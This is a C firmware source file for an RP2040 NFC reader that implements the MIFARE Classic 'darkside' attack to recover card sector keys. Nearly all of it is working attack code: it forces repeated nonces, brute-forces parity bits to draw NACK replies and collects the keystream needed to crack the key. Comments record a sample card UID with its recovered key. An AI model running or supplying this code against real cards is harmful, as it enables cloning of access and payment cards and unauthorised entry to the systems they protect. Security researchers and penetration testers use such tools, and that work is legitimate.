#include "X_mf1_toolbox.h"
#include "X_Mifare.h"
#include "X_Crapto1.h"
#include "X_Crypto1.h"

#include "X_mf1_darkside.h"

#include "libNFC/X_Core0.h"
#include "libNFC/Comm/X_Comm.h"
#include "libNFC/ISO14A/X_14443A_HW.h"
#include "2-NFC/ISO14A/X_ISO14A_App.h"

extern uint8_t Halt_Func(uint8_t is_encry, struct Crypto1State *pcs);
extern uint64_t bytes_to_num(uint8_t *src, uint32_t len);
extern void num_to_bytes(uint64_t n, size_t len, uint8_t* dest);

DarksideCounter nDarksideCounter;

#ifdef Attack_Darkside_EN
/*
E:\project\RP2040\7-GroveNFC\Pico_NFC-20260615DarkSide
20260615：
1、ChameleonUltra的固定Nt算法不适合，16个里面找不到固定的Nt
2、采用连续两个Nt相等的当时确定为固定的Nt
3、部分可解出密码的例子，密码为B4782A52EBA9
    UID: B4 78 2A E9
    targetTyp: 60
    targetBlk: 03
    Nt: 3FC0361E
    par_list: E2 52 2A 3A BA 22 82 0A
    ks_list: 09 0C 08 05 09 09 0E 0A
    UID: B4 78 2A E9
    targetTyp: 60
    targetBlk: 03
    Nt: 116857E4
    par_list: 7E 36 C6 8E E6 6E 1E 56
    ks_list: 09 0D 02 07 0E 09 05 0E
    UID: B4 78 2A E9
    targetTyp: 60
    targetBlk: 03
    Nt: 23D0AEC8
    par_list: 77 9F DF 77 0F D7 97 1F
    ks_list: 0D 03 08 0D 0E 01 02 0B
4、解出为0或者无法解出，则保持Nt不变，改变第四字节的最低位为1，重新获得一组par
*/

/**
* @brief    : Using darkside vulnerability to crack an unknown key
* @param    :dc : DarkSide's core response
* @param    :dp : The core parameter of darkside cracking
* @retval   : Collect successfully returning hf_tag_ok, verify that the corresponding abnormal code is not successfully returned
* ntSyncMax，因改写实现方式--见上面的说明，故暂无作用
*/
//uint8_t darkside_recover_key(uint8_t targetBlk, uint8_t targetTyp, uint8_t firstRecover)
uint8_t darkside_recover_key(uint8_t targetBlk, uint8_t targetTyp,
                             uint8_t firstRecover, uint8_t ntSyncMax, DarksideCore_t *dc,
                             mf1_darkside_status_t *darkside_status) 
{
    uint8_t i, j, k;
    uint8_t buf[20], Par[20], Ntbuf[20], recvbuf[20];
    int16_t recv_len;

    // Card information for fixed use
    static uint32_t uid_ori                 = 0;
    uint32_t uid_cur                        = 0;

    // Fixed random number and random number of each time
    static uint32_t nt_ori                  = 0;
    uint32_t nt_cur                         = 0;

    // Mr_nr changes every time
    static uint8_t par_low                  = 0;
    static uint8_t mf_nr_ar3                = 0;

    // Card interaction communication                         Wow, so neat variable definition
    uint8_t tag_auth[4]                     = { targetTyp, targetBlk, 0x00, 0x00 };
    uint8_t par_list[8]                     = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    uint8_t ks_list[8]                      = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    uint8_t mf_nr_ar[8]                     = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };

    // During the real communication, the length of 8 byte is enough to accommodate all data
    uint8_t par_byte[8]                     = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    uint8_t dat_recv[8]                     = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };

    // Control variable
    uint8_t resync_count                    = 0x00;  // This variable is responsible for counting the current sync clock with the number of attempts of synchronous NT
    uint8_t received_nack                   = 0x00;  // This variable is responsible for whether it receives the reply from Nack
    uint8_t par                             = 0x00;  // This variable is responsible for increasing the puppet school inspection, and the reply of the collision card
    uint8_t status                          = 0x00;  // This variable is responsible for saving card communication status
    uint16_t len                            = 0x00;  // This variable is responsible for saving the data of the card in the communication process to respond to the length of the card
    uint8_t nt_diff                         = 0x00;  // This variable is critical, don't initialize it, because the following is used directly

    // Initialize the static variable if it is the first attack
    if (firstRecover) {
        // Reset key variable
        nt_ori      = 0;
        mf_nr_ar3   = 0;
        par_low     = 0;

        // For the first time, we need to use a card fixed
        if (0 != X_RF14443A_GetUid(mf1_attack_core.u8Mf1ToolBoxUidArray)){
            return 1;
        }
        mifare_end_func();
        sleep_ms(10);
        X_NFCFiledOff();

        uid_ori = bytes_to_num(mf1_attack_core.u8Mf1ToolBoxUidArray, 4);
        //prev_nt = 0;
        //curr_nt = 0;
        // Then you need to fix a random number that may appear
        // collect 16 nts ///////////////////////////////////////
        uint32_t nt_temp[16];
        for (j=0;j<16;j++)
        {
            sleep_ms(100);
            INDICATOR_LED_ON;
            X_NFCFiledOn();
            //step 1: Request and anticollision
            X_RF14443A_Reqa();
            //step 2: fast select
            {
                buf[0] = 0x93;
                buf[1] = 0x70;
                buf[2] = mf1_attack_core.u8Mf1ToolBoxUidArray[0];
                buf[3] = mf1_attack_core.u8Mf1ToolBoxUidArray[1];
                buf[4] = mf1_attack_core.u8Mf1ToolBoxUidArray[2];
                buf[5] = mf1_attack_core.u8Mf1ToolBoxUidArray[3];
                buf[6] = mf1_attack_core.u8Mf1ToolBoxUidArray[4];
                AppendCrcA(buf, 7);
                for(i=0; i<9; i++)
                    Par[i] = oddparity(buf[i]);

                //DarkSide_Delay_Wait;IOO_NFC_LED_TOG;
                RF14443A_Reader_SendData(buf, Par, 1, 9, 0);
                recv_len = RF14443A_Reader_RecvData(recvbuf, 9, 0, 18);

                if(recv_len == 3){
                    //printf("SEL-SAK-CL1: %02x \n", recvbuf[0]);
                }
            }
            //step 3: Authentication, get Nt
            {
                buf[0] = tag_auth[0];
                buf[1] = tag_auth[1];
                AppendCrcA(buf, 2);
                for(i=0; i<4; i++)
                    Par[i] = oddparity(buf[i]);

                RF14443A_Reader_SendData(buf, Par, 1, 4, 0);
                recv_len = RF14443A_Reader_RecvData(Ntbuf, 9, 0, 20);
                if (recv_len != 4){
                    return 2;  //find same-nt error
                }
                printf("nt_ori recv: %d %02X, %02X, %02X, %02X\n", j, Ntbuf[0], Ntbuf[1], Ntbuf[2], Ntbuf[3]);
                nt_temp[j] = bytes_to_num(Ntbuf, 4);
            }
            X_NFCFiledOff();
            INDICATOR_LED_OFF;
        }
        // select nt /////////////////////////////////////////////////////////////////////////////////////
        // 遍历每个元素，统计它在整个数组中出现的次数
        uint8_t max_count=0;

        for (i = 0; i < 16; i++) {
            uint8_t count = 0;
            for (uint8_t j = 0; j < 16; j++) {
                if (nt_temp[j] == nt_temp[i]) {
                    count++;
                }
            }
            // 如果当前数字的出现次数比已知最大值大，更新
            // 如果相等，保留先遇到的（即不更新）
            if (count > max_count) {
                max_count = count;
                nt_ori = nt_temp[i];
            }
        }
        if (max_count < 2){  //no nt repeat
            return 3;  //find same-nt error
        }

        printf("find repeat Nt: %08X\n", nt_ori);
        ///////////////////////////////////////////////////////////////////////////////////////////////////

        /* find nt untile continus-same-nt
        while(1){
            sleep_ms(100);
            INDICATOR_LED_ON;
            X_NFCFiledOn();
            //step 1: Request and anticollision
            X_RF14443A_Reqa();
            //step 2: fast select
            {
                buf[0] = 0x93;
                buf[1] = 0x70;
                buf[2] = u8Mf1ToolBoxUidArray[0];
                buf[3] = u8Mf1ToolBoxUidArray[1];
                buf[4] = u8Mf1ToolBoxUidArray[2];
                buf[5] = u8Mf1ToolBoxUidArray[3];
                buf[6] = u8Mf1ToolBoxUidArray[4];
                AppendCrcA(buf, 7);
                for(i=0; i<9; i++)
                    Par[i] = oddparity(buf[i]);

                //DarkSide_Delay_Wait;IOO_NFC_LED_TOG;
                RF14443A_Reader_SendData(buf, Par, 1, 9, 0);
                recv_len = RF14443A_Reader_RecvData(recvbuf, 9, 0, 18);

                if(recv_len == 3){
                    printf("SEL-SAK-CL1: %02x \n", recvbuf[0]);
                }
            }
            //step 3: Authentication, get Nt
            {
                buf[0] = tag_auth[0];
                buf[1] = tag_auth[1];
                AppendCrcA(buf, 2);
                for(i=0; i<4; i++)
                    Par[i] = oddparity(buf[i]);

                RF14443A_Reader_SendData(buf, Par, 1, 4, 0);
                RF14443A_Reader_RecvData(Ntbuf, 9, 0, 20);
                printf("nt_ori recv: %02X, %02X, %02X, %02X\n", Ntbuf[0], Ntbuf[1], Ntbuf[2], Ntbuf[3]);
                curr_nt = bytes_to_num(Ntbuf, 4);
                printf("curr -- prev %08X %08X\n", curr_nt, prev_nt);
                if (curr_nt == prev_nt)
                {
                    nt_ori = curr_nt; 
                    printf("nt_ori recv ok\n");
                    X_NFCFiledOff();
                    INDICATOR_LED_OFF;
                    break;
                }
                prev_nt = curr_nt;
            }
            X_NFCFiledOff();
            INDICATOR_LED_OFF;
        }
        */
    } 
    else {
        // we were unsuccessful on a previous call.
        // Try another READER nonce (first 3 parity bits remain the same)
        mf_nr_ar3++;
        mf_nr_ar[3] = mf_nr_ar3;
        par = par_low;
    }

    while(true)
    {
        nDarksideCounter.loop ++;
        sleep_ms(100);
        INDICATOR_LED_ON;
        // Reset the receiving sign of NACK
        received_nack = 0;
        X_NFCFiledOn();
        //step 1: Request and anticollision
        X_RF14443A_Reqa();

        //step 2: fast select
        {
            buf[0] = 0x93;
            buf[1] = 0x70;
            buf[2] = mf1_attack_core.u8Mf1ToolBoxUidArray[0];
            buf[3] = mf1_attack_core.u8Mf1ToolBoxUidArray[1];
            buf[4] = mf1_attack_core.u8Mf1ToolBoxUidArray[2];
            buf[5] = mf1_attack_core.u8Mf1ToolBoxUidArray[3];
            buf[6] = mf1_attack_core.u8Mf1ToolBoxUidArray[4];
            AppendCrcA(buf, 7);
            for(i=0; i<9; i++)
                Par[i] = oddparity(buf[i]);

            //DarkSide_Delay_Wait;IOO_NFC_LED_TOG;
            RF14443A_Reader_SendData(buf, Par, 1, 9, 0);
            recv_len = RF14443A_Reader_RecvData(recvbuf, 9, 0, 18);

            if(recv_len == 3){
                //printf("SEL-SAK-CL1: %02x \n", recvbuf[0]);
            }
        }

        //step 3: Authentication, get Nt
        {
            {
                buf[0] = tag_auth[0];
                buf[1] = tag_auth[1];
                AppendCrcA(buf, 2);
                for(i=0; i<4; i++)
                    Par[i] = oddparity(buf[i]);

                RF14443A_Reader_SendData(buf, Par, 1, 4, 0);
                recv_len = RF14443A_Reader_RecvData(Ntbuf, 9, 0, 20);
                if (recv_len != 4){
                    X_PIOCapture1Deinit();
                    X_NFCFiledOff();
                    return 4;  //recv error or tag removed
                }
                printf("nt recv: %02X, %02X, %02X, %02X\n", Ntbuf[0], Ntbuf[1], Ntbuf[2], Ntbuf[3]);
                uint32_t curr_nt = bytes_to_num(Ntbuf, 4);

                if (curr_nt != nt_ori)
                {

                }
                else
                {
                    nDarksideCounter.nt ++;
                    printf("nt not changed! ");
                    //2.Only get Nt, Dont care about auth result, 
                    //for DarkSide attack, even if auth failed, we can still get Nt and perform the attack; 
                    //success or failure of auth only affects whether we can read/write data, but not affect the attack itself; 
                    //this is also why in the official demo, even if auth failed, they still print the Nt value and perform the attack
                    //Originally, we only need to send PAR, and use every bit of them as a school test.
                    // But the sending function we implemented only supports one UINT8_T, that is, a byte as a bit
                    // Therefore, we need to replace the communication writing of PM3 into our.
                    // There are not many times here anyway, we directly expand the code for conversion
                    par_byte[0] = par >> 7 & 0x1;
                    par_byte[1] = par >> 6 & 0x1;
                    par_byte[2] = par >> 5 & 0x1;
                    par_byte[3] = par >> 4 & 0x1;
                    par_byte[4] = par >> 3 & 0x1;
                    par_byte[5] = par >> 2 & 0x1;
                    par_byte[6] = par >> 1 & 0x1;
                    par_byte[7] = par >> 0 & 0x1;

                    RF14443A_Reader_SendData(mf_nr_ar, par_byte, 1, 8, 0);
                    if (1 == RF14443A_Reader_RecvData(dat_recv, 9, 1, 20))  received_nack = 1;
                    else
                    {

                    }

                    // Receive answer. This will be a 4 Bit NACK when the 8 parity bits are OK after decoding
                    if (received_nack) 
                    {
                        nDarksideCounter.nack ++;
                        printf("the parity is OK: %d\n", nt_diff);
                        if (nt_diff == 0) {
                            // there is no need to check all parities for other nt_diff. Parity Bits for mf_nr_ar[0..2] won't change
                            par_low = par & 0xE0;
                        }

                        par_list[nt_diff] = (par * 0x0202020202ULL & 0x010884422010ULL) % 1023;
                        ks_list[nt_diff] = dat_recv[0] ^ 0x05;  // xor with NACK value to get keystream

                        // Test if the information is complete
                        if (nt_diff == 0x07) {
                            break;
                        }

                        nt_diff = (nt_diff + 1) & 0x07;
                        mf_nr_ar[3] = (mf_nr_ar[3] & 0x1F) | (nt_diff << 5);
                        par = par_low;
                    } 
                    else 
                    {
                        // No NACK.
                        if (nt_diff == 0) {
                            par++;
                            if (par == 0) {    // tried all 256 possible parities without success. Card doesn't send NACK.
                                printf("Card doesn't send NACK...\n");
                            }
                        } 
                        else {
                            par = ((par + 1) & 0x1F) | par_low;
                            if (par == par_low) {    // tried all 32 possible parities without success. Got some NACK but not all 8...
                                printf("Card sent only %i/8 NACK.", nt_diff);
                            }
                        }
                    }
                }
            }
            X_NFCFiledOff();
            INDICATOR_LED_OFF;
        }
    }
    
    printf("UID: %08X\n", uid_ori);
    printf("targetTyp: %02X\n", tag_auth[0]);
    printf("targetBlk: %02X\n", tag_auth[1]);
    printf("Nt: %08X\n", nt_ori);
    printf("par_list: %02X %02X %02X %02X %02X %02X %02X %02X\n", \
        par_list[0], par_list[1], par_list[2], par_list[3], par_list[4], par_list[5], par_list[6], par_list[7]);
    printf("ks_list: %02X %02X %02X %02X %02X %02X %02X %02X\n", \
        ks_list[0], ks_list[1], ks_list[2], ks_list[3], ks_list[4], ks_list[5], ks_list[6], ks_list[7]);
    printf("mf_nr_ar: %02X %02X %02X %02X %02X %02X %02X %02X\n", \
        mf_nr_ar[0], mf_nr_ar[1], mf_nr_ar[2], mf_nr_ar[3], mf_nr_ar[4], mf_nr_ar[5], mf_nr_ar[6], mf_nr_ar[7]);

    num_to_bytes(uid_ori, 4, dc->uid);
    num_to_bytes(nt_ori, 4, dc->nt);
    memcpy(dc->par_list, par_list, sizeof(dc->par_list));
    memcpy(dc->ks_list, ks_list, sizeof(dc->ks_list));
    memcpy(dc->nr, mf_nr_ar, sizeof(dc->nr));
    memcpy(dc->ar, mf_nr_ar + 4, sizeof(dc->ar));

    *darkside_status = DARKSIDE_OK;

    return 0;
}

#if 1
DarksideCore_t test_dc;
uint8_t X_darkside_demo()
{
    mf1_darkside_status_t test_darkside_status;
    
    uint64_t SNkeyKnown;
    uint32_t SNuid;
    uint8_t SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType;

	SNkeyKnown = mf1_attack_core.keyKnown;
    SNblkKnown = mf1_attack_core.blkKnown;
    SNtypKnown = mf1_attack_core.typKnown;
    SNtargetBlock = mf1_attack_core.targetBlock;
    SNtargetType = mf1_attack_core.targetType;

    uint8_t res;

    X_NFCFiledOn();
    RF14443A_Carrier_On_Delay(2000);  //2000*2.36us=4.72ms
    X_PIOCapture1Init();

    nDarksideCounter.loop = 0;
    nDarksideCounter.nt = 0;
    nDarksideCounter.nack = 0;
    //res = darkside_recover_key(0x03, 0x60, 1, 0, &test_dc, &test_darkside_status);
    res = darkside_recover_key(SNtargetBlock, SNtargetType, 1, 0, &test_dc, &test_darkside_status);
    if (res != 0){
        X_PIOCapture1Deinit();
        X_NFCFiledOff();
        printf("Darside-1 err: %d\n", res);  
    }
    return res; 
    /*
    nDarksideCounter.loop = 0;
    nDarksideCounter.nt = 0;
    nDarksideCounter.nack = 0;
    //darkside_recover_key(0x03, 0x60, 0, 0, &test_dc, &test_darkside_status);
    darkside_recover_key(SNtargetBlock, SNtargetType, 0, 0, &test_dc, &test_darkside_status);
    X_PIOCapture1Deinit();
    X_NFCFiledOff();
    printf("Darside-0 err: %d\n", res);
    */
}
#endif

#endif